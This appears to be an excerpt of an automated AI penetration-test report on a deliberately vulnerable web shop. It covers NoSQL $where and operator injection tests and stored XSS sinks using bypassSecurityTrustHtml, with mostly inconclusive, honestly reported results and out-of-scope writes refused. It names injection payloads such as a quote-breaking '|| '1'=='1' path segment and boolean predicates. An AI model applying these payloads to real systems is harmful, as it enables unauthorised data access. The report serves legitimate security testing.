clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms id is either Number()-cast (challenge disabled) or truncated-but-unsanitized (challenge enabled) before being concatenated into the $where string, consistent with the reported ineffective-control mechanism.
QA interpretation from review 1. Step 4 (observed). Baseline id='1' returns a non-empty review set, establishing the sink is reachable and functioning normally for a plain numeric id.
QA interpretation from review 1. Step 5 (open). All boolean true/false/other predicate variants (steps 5-13) returned an identical empty array regardless of predicate truth value, so no differential signal was observed to prove $where injection; this is consistent with the unresolved prerequisite (challenge flag state) causing Number(NaN) coercion rather than string concatenation, which the test agent correctly flagged as unproven.
QA interpretation from review 1. Step 16 (observed). proof_feedback rejected citing step 15 (a read_response, not an answered http_request) for the negative verdict; the agent's final rationale correctly restricts citations to steps 4-13 and reports an honest inconclusive result rather than a disallowed negative claim.
```

</details>
<details>
<summary>T-041 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/:id/reviews
  hypothesis: id is concatenated into a $where JS predicate; injecting a boolean predicate changes whether reviews
    for product 1 are returned
- step: 16
  path: /rest/products/:id/reviews
  hypothesis: id is concatenated unquoted into a $where JS numeric predicate; injecting an unquoted boolean predicate
    changes whether reviews for product 1 are returned
```

**Test agent's explanation** (not proof)

```text
Two independent boolean-injection experiments (quoted string-context predicate and unquoted numeric-context predicate) against /rest/products/:id/reviews each ran true/false control pairs twice. In both experiments, true and false predicates produced identical empty-array responses, indistinguishable from the baseline-failing Number() cast path, not a live $where predicate evaluation. No behavioural difference between true and false conditions was observed in either context, so the injection could not be demonstrated to reach a live $where clause.
```

**Other observations** (not verified)

```text
All true/false predicate variants in both quoted and unquoted forms returned identical empty-array responses, consistent with id being rejected by a Number() cast rather than reaching a live $where injection path.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Runtime prerequisite Responses to true and false injected predicates are identical empty arrays, consistent with the id being rejected as NaN by a Number() cast rather than reaching a live $where injection path: observed (recorded steps [5, 6, 18, 19]).
Experiment without proof: the true predicates produced an empty observation; choose a signal present when the condition holds
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 4 (observed). Baseline numeric id '1' returns non-empty review data, establishing the control is sensitive to a working query.
QA interpretation from review 1. Step 5 (observed). True predicate injected both quoted and unquoted returns empty data, identical to the false predicate, across two repeated contexts (steps 5-8, 10-13, 18-21, 23-26), meeting the contract's two-context requirement for a negative verdict on these specific inputs.
QA interpretation from review 1. Step 16 (open). Whether the uniform empty result stems from genuine predicate-injection failure (challenge enabled but blocked) or from the Number() cast path (challenge disabled) silently rejecting all non-numeric ids remains unresolved, since the runtime flag state was never checked.
QA interpretation from review 2. Step 29 (open). check_prerequisite recorded the same identical empty-array response pattern already seen in steps 5,6,18,19 but did not independently establish whether the runtime challenge flag gating the $where path vs. the Number() cast path is enabled, leaving that prerequisite unresolved.

Step 29's check_prerequisite does not actually determine the runtime state of the challenge flag. It restates the already-recorded identical empty-array responses as the 'condition' and echoes them back as 'observed'. This doesn't distinguish (a) challenge disabled -> Number() cast -> NaN -> empty regardless of predicate truth, from (b) challenge enabled -> $where reached but predicate genuinely fails. The not-reproducible verdict still rests on evidence consistent with the vulnerable path never being exercised.
Follow-up question: Is there an action independent of the id-predicate responses (e.g. reading the challenge-flag/config state) to establish whether noSqlCommandChallenge is active in this instance, so the negative result can be attributed to a specific code path?
```

</details>
<details>
<summary>T-041: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-042"></a>
<details>
<summary>T-042 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/track-order/:id
  hypothesis: The id path segment is spliced unescaped into a server-side $where predicate; a quote-breaking payload
    that re-closes the string with an always-true/false predicate changes whether orders are returned, proving NoSQL
    injection.
- step: 20
  path: /rest/track-order/:id
  hypothesis: 'Testing a second declared context: an unquoted numeric predicate (no apostrophes) spliced into the
    id, to check whether operator/space stripping also neutralizes injection without quote-breaking.'
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: the true and false controls answer differently, so this is no negative result (experiment of step 4). Agent's claim: The finding claims a quote-breaking id in the path reaches an unescaped $where predicate, allowing boolean-based NoSQL injection to return other customers' orders. Source (step 1) shows a sanitization branch that strips all non-word characters from the id (replace(/[^\w-]+/g, '') unless the reflectedXssChallenge is enabled, which uses truncation instead. Two independent boolean experiments were run in two declared contexts: (1) a quote-breaking payload intended to re-close the string literal and inject an always-true/false JS predicate, and (2) an unquoted numeric predicate with no apostrophes. In both contexts, baseline, true, and false variants (each repeated twice) produced identical response lengths within each context (79 bytes for context 1's four variants, 57 bytes for context 2's four variants), with no split between true and false classes. This indicates the sanitizing regex strips the injected operators/characters before they reach the $where sink, so the predicate never actually executes as injected logic — consistent with the stripping branch being active in this runtime configuration. No behavioral difference between true and false predicates was observed in either context, so the injection could not be demonstrated against the live target in its current state.
```

**Other observations** (not verified)

```text
Source shows a conditional sanitization branch at trackOrder.ts:15 that strips non-word characters unless reflectedXssChallenge is enabled, which likely explains the lack of observable injection effect in this run's configuration.
The alternate code path (reflectedXssChallenge enabled, using utils.trunc instead of stripping) was not tested and remains an open question for a differently configured instance.
Experiment without proof: the complementary true predicates did not produce the same observation
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 6 (observed). True predicate payload (874056===874056) returned length-79 response with apostrophes/operators stripped and concatenated literally, indicating non-word stripping sanitizer is active in this runtime config.
QA interpretation from review 1. Step 9 (observed). False predicate payload (877607!==877607) returned the same length (79) as the true predicate variants, showing no behavioral difference between true/false conditions under the current sanitization branch.
QA interpretation from review 1. Step 15 (open). The test tool flagged that complementary true predicates did not produce distinguishable observations and requested a second declared context (e.g. numeric) before a negative verdict could be supported; this second context was not attempted.
QA interpretation from review 2. Step 22 (observed). Numeric (unquoted) true predicate produced identical length (57 bytes) to false predicate, mirroring the quote-breaking context's identical 79-byte results, satisfying the two-context requirement for a negative result on this hypothesis under the active branch.
QA interpretation from review 2. Step 1 (open). Source shows a second branch (utils.trunc) active only when reflectedXssChallenge is enabled, which would not strip quote characters; this branch's runtime activation state was never checked, leaving potential exploitability under that configuration unresolved.

Both declared contexts (quote-breaking at steps 5-14 and unquoted numeric at steps 21-30) now show identical response bytes across true/false predicate variants, consistent with the non-word-stripping branch neutralizing injection when reflectedXssChallenge is disabled. However, source (step 1) shows an alternate branch using utils.trunc (not stripping) when reflectedXssChallenge is enabled; that branch retains quote characters and was never exercised or distinguished at runtime in either context.
Follow-up question: Can a check_prerequisite or read_context call determine the current reflectedXssChallenge flag state, so the conclusion can state whether the untested trunc-only branch (which would not strip quotes) is active or excluded in this runtime, rather than leaving it fully open?

The rationale text submitted with the inconclusive verdict is garbled ('indicative, not proven: the true and false controls answer differently, so this is no negative result (experiment of step 4)') and does not clearly state the actual finding: uniform output lengths across true/false predicates in both contexts indicate the sanitizer neutralizes the payload under the currently active code branch.
Follow-up question: Can the verdict rationale be rewritten plainly to state that identical outputs across true/false predicates in two contexts show no observable injection effect under the active sanitization branch, while the untested trunc-only branch remains an open, distinct code path?
```

</details>
<details>
<summary>T-042 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/track-order/:id
  hypothesis: If the id path segment is embedded unsanitized in the $where predicate, a quote-breaking payload that
    makes the predicate always-true returns orders while an always-false one returns none, differing from a non-matching
    baseline.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: The boolean experiment (plan step 5) used a non-matching baseline id, so all recorded responses (steps 6-15) came from the id-echo fallback path (result.data[0]={orderId:id}) rather than an actual $where query match. True and false predicate controls produced textually different but structurally uniform fallback responses, not a genuine boolean split over real order data. No existing order id was available to re-run the test against a real record within the remaining budget, so the hypothesis that the $where predicate executes injected JS and discloses other customers' orders could not be confirmed or refuted with the required behavioural-difference proof. Earlier proof attempt was not accepted: the selected JSON field is absent in a baseline answer; correct it with revise_observation (experiment of step 5)
```

**Other observations** (not verified)

```text
All responses for both true and false predicate controls returned length 77 with text differing only by the literal injected characters, consistent with the fallback echo path at trackOrder.ts rather than a real $where evaluation.
No prerequisite existing order id was fetched to retest against a real matching record.
Prerequisite read: GET /rest/track-order/1' || '1'=='1, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: the complementary true predicates did not produce the same observation
Experiment without proof: the selected JSON field is absent or null in every recorded answer; inspect read_response and select the result field with revise_observation
```

#### Technical QA

needs-attention. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
QA interpretation from review 1. Step 6 (observed). Baseline 'nonexistentorderzzz' (non-matching, not an existing order id) returns the id echoed back via the fallback branch, length 63.
QA interpretation from review 1. Step 7 (open). True predicate payload returns a response that echoes the raw injected text (length 77), identical in shape to the false predicate response (step 8), leaving open whether this reflects sanitization or simply the fallback firing because no real id was matched in the first place.

Variant-002 prerequisite was 'Existing orders in the datastore' with expected observation of true/false count differences on real orders. The executed experiment (steps 6-15) used baseline 'nonexistentorderzzz', never matching a real order, so every response comes from the fallback echo (result.data[0]={orderId:id}), not a real query match. The negative control 'Valid order id returns one order' was never actually run against a matching id.
Follow-up question: Can you rerun the boolean test using a known existing order id as baseline instead of a non-matching placeholder, so predicates are evaluated against a real record rather than the id-echo fallback?

The proposed verdict concludes no orders were retrieved by the predicate in either case, but all observed responses just echo the raw input text, which is explained by the fallback-on-empty-result code path, not necessarily by sanitization. Since baseline never matched a real record, the data doesn't show whether $where executed the injected JS at all.
Follow-up question: Using a baseline id that matches an existing order, can you compare true vs false predicate outcomes on that same real id to determine whether the $where clause actually evaluates injected JS?
```

</details>
<details>
<summary>T-042: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-118"></a>
<details>
<summary>T-118: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/products/reviews
  hypothesis: id accepts a Mongo operator object ($ne) in the findOne/update predicate, letting account-1 like a
    review they never liked, matched via operator instead of exact id.
- step: 11
  path: /rest/products/reviews
  hypothesis: id accepts a Mongo $in operator object, letting account-1 like a review never liked by matching via
    operator instead of exact id; update result nModified field distinguishes a match from no match.
```

**Test agent's explanation** (not proof)

```text
Source confirms req.body.id is passed unsanitized into findOne/update predicates (step 1), consistent with NoSQL operator injection. The control-character probe (steps 6-9) showed no engine error distinguishing break/balance $regex payloads. A follow-up boolean plan using $in/$nin to test nModified (step 11) was accepted, but its generated write controls could not be sent: the intrusive-mode marker requirement (VER-014) blocked the baseline control payload since it must reference an existing review id without a marker, and the controller's write-attempt budget was exhausted before a valid control could be sent (steps 12-15). No comparable successful true/false behavioural difference was obtained, so the injection could not be proven or disproven within the available budget.
```

**Other observations** (not verified)

```text
Source at routes/likeProductReviews.ts:25 shows req.body.id used directly as _id in findOne and update without type/schema validation, which is the mechanism the finding describes.
The control-character probe for the operator input did not reveal an engine error distinguishing break vs balance payloads.
The write-control send for the $in/$nin boolean test was refused twice due to the marker requirement on write payloads naming an existing record, exhausting the retry budget for this attempt category.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the controls stopped at step 12, where control 'baseline #1' got no answer
Experiment without proof: the controls stopped at step 14, where control 'baseline #1' got no answer
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms req.body.id flows unsanitized into findOne/update predicates, consistent with the NoSQL operator-injection hypothesis at the identified sink.
QA interpretation from review 1. Step 10 (open). Control-character probe on $regex payloads produced no distinguishing engine error between break/balance variants, leaving syntax-level injection unconfirmed.
QA interpretation from review 1. Step 13 (open). The $in/$nin behavioral-difference plan could not be executed because the write-control marker requirement (VER-014) blocked the baseline payload, and retries were exhausted before a valid control was sent.
QA interpretation from review 1. Step 15 (open). Second attempt at sending the marker-compliant baseline control also failed, exhausting the recovery budget for this experiment without obtaining a true/false behavioral signal.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-028"></a>
<details>
<summary>T-028: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Source analysis confirms feedback.comment is concatenated into HTML and rendered via bypassSecurityTrustHtml+innerHTML in about.component.ts (lines 118-120), consistent with the stored XSS mechanism described. However, the controller repeatedly refused the POST /api/Feedbacks/ write needed to store the proof payload, both as a direct http_request and via derive_request citing the feedback.service.ts save() method, stating the route is not within this finding's declared resources. Without being able to create a feedback record containing the marker payload, no browser_check could be performed to observe script execution. No write or browser execution evidence was obtained, so the finding cannot be confirmed or ruled out at runtime.
```

**Other observations** (not verified)

```text
Source at about.component.ts:118-120 shows feedback.comment HTML-concatenated and passed through sanitizer.bypassSecurityTrustHtml before rendering, matching the described sink.
feedback.service.ts save() targets POST /api/Feedbacks/ with comment/rating/captchaId/captcha fields.
All attempts to send the write (direct http_request and derive_request) were refused by the controller as outside this finding's permitted routes/resources.
No browser_check was performed since no payload was ever stored.
Prerequisite read: GET /rest/captcha/, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms feedback.comment is concatenated into HTML and passed through bypassSecurityTrustHtml then innerHTML, matching the described sink.
QA interpretation from review 1. Step 7 (open). Direct POST to /api/Feedbacks/ to store the XSS marker payload was refused as outside this finding's declared resources.
QA interpretation from review 1. Step 9 (open). derive_request attempts to synthesize the write route from feedback.service.ts and about.component.ts evidence were also refused for lacking recorded evidence of this exact POST route.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-029"></a>
<details>
<summary>T-029: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Source confirms the sink: administration.component.ts bypasses Angular sanitization via bypassSecurityTrustHtml on feedback.comment and binds it with innerHTML in the admin table/detail dialog, so stored feedback comments are not sanitized client-side. However, proving exploitation requires posting a feedback comment containing the XSS marker payload via POST /api/Feedbacks, which requires a CAPTCHA (captchaId + answer) obtained from a captcha-generation endpoint. Attempts to locate/fetch that endpoint (/api/Captchas, /api/Captchas/) returned 500 'Unexpected path' errors, and the remaining request budget was exhausted before the actual route registration could be located and verified via source. Without a valid captchaId/answer pair, the write to /api/Feedbacks cannot be sent, so no browser_check with an executed marker could be performed. No negative evidence was gathered either (no confirmed working submission path was tested), so this closes as inconclusive rather than not-reproducible or confirmed.
```

**Other observations** (not verified)

```text
administration.component.ts line 90-92 confirms feedback.comment is passed through sanitizer.bypassSecurityTrustHtml then bound via innerHTML, matching the finding's described sink/control-absent pattern.
POST /api/Feedbacks requires verify.forgedFeedbackChallenge() and verifyCaptcha() middleware (server.ts lines 432-436), meaning a valid CAPTCHA answer must be fetched first.
Guessed captcha-fetch paths /api/Captchas and /api/Captchas/ both returned HTTP 500 'Unexpected path' errors, not a valid captcha object; the real mounted route was not located within the remaining tool budget.
Prerequisite read: GET /api/Captchas/, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /api/Captchas, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 7 (observed). GET /api/Captchas/ returned 500 Unexpected path, indicating wrong route guess rather than a tested reachability result.
QA interpretation from review 1. Step 8 (open). GET /api/Captchas also 500; the correct captcha-fetch route was never located or confirmed via source before the budget ran out, leaving the write-and-execute test path unattempted.
QA interpretation from review 2. Step 6 (observed). routes/captcha.ts confirms verifyCaptcha middleware requires a stored CaptchaModel entry matching captchaId and answer, so POST /api/Feedbacks cannot succeed without first calling whatever route serves the 'captchas()' handler.
QA interpretation from review 2. Step 10 (open). search for 'captchaId' located usages but not the actual route registration line for the captcha-generation GET endpoint; the real path remains unidentified, leaving the prerequisite check incomplete rather than confirmed unmet.

The agent never located the actual mount point for the captcha-generation route. It searched for 'api.get(\'/captchas' and 'captchaId' but never searched for how the 'captchas' function exported from routes/captcha.ts is registered in server.ts (e.g. grep for 'captchas(' or 'captchas())' as an app.get call). Without that, the 401/500 responses from guessed paths /api/Captchas and /api/Captchas/ do not establish that the captcha prerequisite is unmet -- they only show the guessed paths are wrong.
Follow-up question: Search server.ts specifically for the call site of the imported 'captchas' function (e.g. 'captchas()' or 'app.get(' lines near the captcha import at server.ts:101) to find the real GET route for captcha generation, then retry http_request against that exact path before concluding the prerequisite cannot be met.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-030"></a>
<details>
<summary>T-030: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Source confirms the sink: filterTable() at search-result.component.ts:146 passes the unsanitized q query parameter through bypassSecurityTrustHtml and binds it via innerHTML, with the route registered at path 'search' in app.routing.ts. However, repeated browser_check attempts against /#/search?q=... were refused by the tool controller as 'no matching route in this finding or its operator-declared resources', with no further attempts remaining. Since browser_check execution is mandatory to confirm an XSS finding, and the tool consistently refused to run it despite the route being source-evidenced, no runtime proof of script execution could be obtained within the available budget.
```

**Other observations** (not verified)

```text
Source at search-result.component.ts:146 shows queryParams.q is trimmed and passed to sanitizer.bypassSecurityTrustHtml with no encoding, consistent with the finding.
Route 'search' -> SearchResultComponent is registered in frontend/src/app/app.routing.ts line 179.
All browser_check calls to /#/search?q=... were refused by the tool as having no matching route in this finding, preventing runtime execution proof.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). browser_check for /#/search?q=... was refused as having no matching route declared for this finding (proof_contract routes field states 'no route in this finding'), confirming the capability gap rather than a test error.
QA interpretation from review 1. Step 8 (observed). Source-level confirmation that SearchResultComponent is registered at route path 'search' in app.routing.ts, establishing the sink is reachable in source but not that it was operator-declared as a testable route.
QA interpretation from review 1. Step 11 (open). Final retry with alternate encoding of the payload still refused by the tool controller; no remaining attempts to demonstrate execution of the marker, so runtime confirmation of script execution remains unresolved within budget.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-003"></a>
<details>
<summary>T-003 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
Source review found searchValue is typed as SafeHtml and bound via [innerHTML] in search-result.component.html, but no live assignment in search-result.component.ts was located that passes the query parameter through a DomSanitizer bypass method; matches for bypassSecurityTrust* on queryParam only appeared in static codefix exercise files (data/static/codefixes/*), not in the live component. The filterTable() method body, which is invoked on route changes, was not fully read before the step budget was exhausted, so the assignment path for searchValue from the query string remains unconfirmed. No http_request or browser_check was performed since the sink/source linkage for variant-002 (GET /#/search) was not evidenced in live code, and proof for an XSS finding requires a browser_check showing payload execution, which was not attempted without a confirmed sink.
```

**Other observations** (not verified)

```text
Static codefix files (data/static/codefixes/localXssChallenge_*.ts, xssBonusChallenge_*.ts) show the vulnerable pattern of bypassSecurityTrustResourceUrl/Html on a queryParam-derived searchValue, but these are example/fix files, not the live component source.
The live search-result.component.ts was read through ngAfterViewInit and into trustProductDescription; the filterTable() method, which likely sets searchValue from route query params, was not read before the step budget ended.
No network requests were made for this finding; this run only did source reads.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 9 (observed). ngAfterViewInit calls filterTable() and subscribes to router events to re-call it, but the method body of filterTable() was not read, leaving the actual assignment site for searchValue unexamined.
QA interpretation from review 1. Step 10 (open). Literal-string search for 'this.searchValue' only matched static codefix exercise files, not the live component; this does not rule out an assignment via differently-structured code inside filterTable() that the search would miss.
QA interpretation from review 2. Step 9 (observed). Confirms searchValue is typed as SafeHtml and bound via [innerHTML] in the template, and filterTable() is invoked on load and on every router navigation, but its body (the plausible assignment site from route query params) was not read.
QA interpretation from review 2. Step 10 (open). Literal-string search for 'this.searchValue' only matched static codefix exercise files, not the live component; this does not rule out an assignment inside filterTable() via a different call pattern, leaving the sink linkage for the q parameter unconfirmed.
```

</details>
<details>
<summary>T-003 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: The finding's declared routes are limited to GET /api/Feedbacks and GET /#/search. The only write capable of injecting the XSS marker, POST /api/Feedbacks, is outside those declared routes and was refused by the controller as not matching this finding's allowed resources (step 7). Without a way to store a malicious comment that is then fetched by GET /api/Feedbacks and rendered via bypassSecurityTrustHtml/innerHTML on the About page, no browser_check can observe marker execution. Source review (step 3) confirms the sink mechanism (feedbacks[i].comment concatenated into HTML, bypassSecurityTrustHtml, then rendered) exists in code, but this is static evidence, not runtime proof, and the required write to populate the payload could not be sent within this finding's scope. Earlier proof attempt was not accepted: declare a hypothesis and cite a reference plus a fresh test attempt
```

**Other observations** (not verified)

```text
Source at frontend/src/app/about/about.component.ts shows comment concatenation into HTML and bypassSecurityTrustHtml before rendering (step 3), consistent with the reported mechanism, but no runtime write was permitted to exercise it.
POST /api/Feedbacks was attempted with the marker payload and captcha prerequisites but refused as out-of-scope for this finding's declared routes (step 7).
Prerequisite read: GET /rest/captcha/, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). Source read confirms the sink mechanism: feedback comment is concatenated into an HTML string and passed through bypassSecurityTrustHtml with no escaping, matching the finding's mechanism trace.
QA interpretation from review 1. Step 7 (open). The POST /api/Feedbacks write needed to plant the XSS marker was refused as outside this variant's declared routes (GET /api/Feedbacks, GET /#/search), so no browser_check could observe marker execution; this is a scope constraint, not a disproof.
```

</details>
<details>
<summary>T-003: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-103"></a>
<details>
<summary>T-103: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The sink (innerHTML via bypassSecurityTrustHtml on user.email) was confirmed present in source (step 1). However, the registration write to /api/Users needed to inject the payload email could not be executed: direct http_request attempts were refused as out of scope (steps 4,7), and derive_request citing server.ts route declarations was refused as not qualifying evidence (steps 5,8). No recorded application form/link evidence for the registration POST was established before the budget was exhausted, so the payload was never stored and no browser_check could be run against the admin page to observe execution. No proof of exploitation was obtained.
```

**Other observations** (not verified)

```text
Sink confirmed via read_source: administration.component.ts uses sanitizer.bypassSecurityTrustHtml on user.email without encoding (step 1).
Registration route /api/Users identified in server.ts (steps 3,6) but no permitted write path (http_request or derive_request) could be established within budget to actually inject the test payload.
No browser_check was performed because no stored payload or write response existed to render.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Confirms the sink: administration.component.ts line 74 wraps user.email in bypassSecurityTrustHtml and renders it, matching the finding's described sink.
QA interpretation from review 1. Step 4 (open). Direct http_request to /api/Users was refused as having no matching route in this finding, so the registration input path was not reached.
QA interpretation from review 1. Step 8 (open). derive_request against /api/Users was refused because server.ts route declarations do not qualify as finding evidence or a recorded application form/link, leaving the registration write path untested.
QA interpretation from review 1. Step 10 (open). register.component.ts was located but not read far enough to find the form submission call that might qualify as evidence for deriving a registration request.
QA interpretation from review 2. Step 1 (observed). Sink confirmed in source: user.email wrapped in HTML span and passed to bypassSecurityTrustHtml/innerHTML without encoding, matching the finding's described vulnerability.
QA interpretation from review 2. Step 4 (open). Direct http_request to POST /api/Users to inject the XSS payload email was refused as out of scope for this finding, leaving the registration input path unreached.
QA interpretation from review 2. Step 8 (open). derive_request attempts citing server.ts route declarations were refused as non-qualifying evidence, so no application form/link evidence was established to construct the registration request before the budget was exhausted.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-104"></a>
<details>
<summary>T-104: test plan, the test agent's explanation, evidence review</summary>

**Other observations** (not verified)

```text
Evidence rendering stopped at the execution deadline; screenshots may be missing.
Prerequisite read: GET /rest/products, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/products/1, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: time.
```

</details>

<a id="details-t-095"></a>
<details>
<summary>T-095: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 5 (observed). Source shows PUT /api/Products/:id is commented out in server.ts, indicating the write route to Product.description is disabled in the current route configuration.
QA interpretation from review 1. Step 7 (open). Direct PUT attempt to /api/Products/1 was refused as having no matching route in this finding, leaving the reachability of the description setter's vulnerable branch unconfirmed.
QA interpretation from review 2. Step 5 (observed). server.ts shows PUT /api/Products/:id is commented out (vuln-line marker), indicating no enabled REST write route to Product.description via that endpoint.
QA interpretation from review 2. Step 7 (observed). Direct PUT request to /api/Products/1 with the XSS marker payload was refused as having no matching route in this finding, confirming the route is unavailable for testing.
QA interpretation from review 2. Step 2 (open). restfulXssChallenge references found in frontend code and models/challenge.ts, but no route serving writes to the description field via an enabled path was identified.
QA interpretation from review 2. Step 1 (observed). Source confirms the challenge-flag branch at models/product.ts skips sanitizeSecure when restfulXssChallenge is enabled, but this establishes code logic only, not runtime reachability.

Step 5's source read shows the PUT /api/Products/:id route is commented out in server.ts, and step 7's direct PUT attempt to that path was refused as having no matching route in this finding's declared resources. No enabled write route to Product.description was identified, so the evidenced challenge-flag branch at models/product.ts:54-61 was never actually reached at runtime.
Follow-up question: Is there any currently enabled route (POST /api/Products for creation, an admin panel action, or another endpoint) that writes to Product.description, allowing the sanitizer-bypass branch to be exercised and the marker payload observed rendering?

The finding's scenario and mechanism_trace cover three sinks: Product.description (models/product.ts:61), and User username/email setters, plus Feedback setters mentioned in controls_in_place. All recorded steps (1-7) addressed only Product.description; no read_source, search_source, or http_request step examined the User or Feedback setter code paths or attempted a write to them.
Follow-up question: Can the User username/email setter code and a write route to it (e.g., profile update or registration) be located and exercised to determine whether the legacy-sanitizer-or-none branch is reachable at runtime?
```

</details>
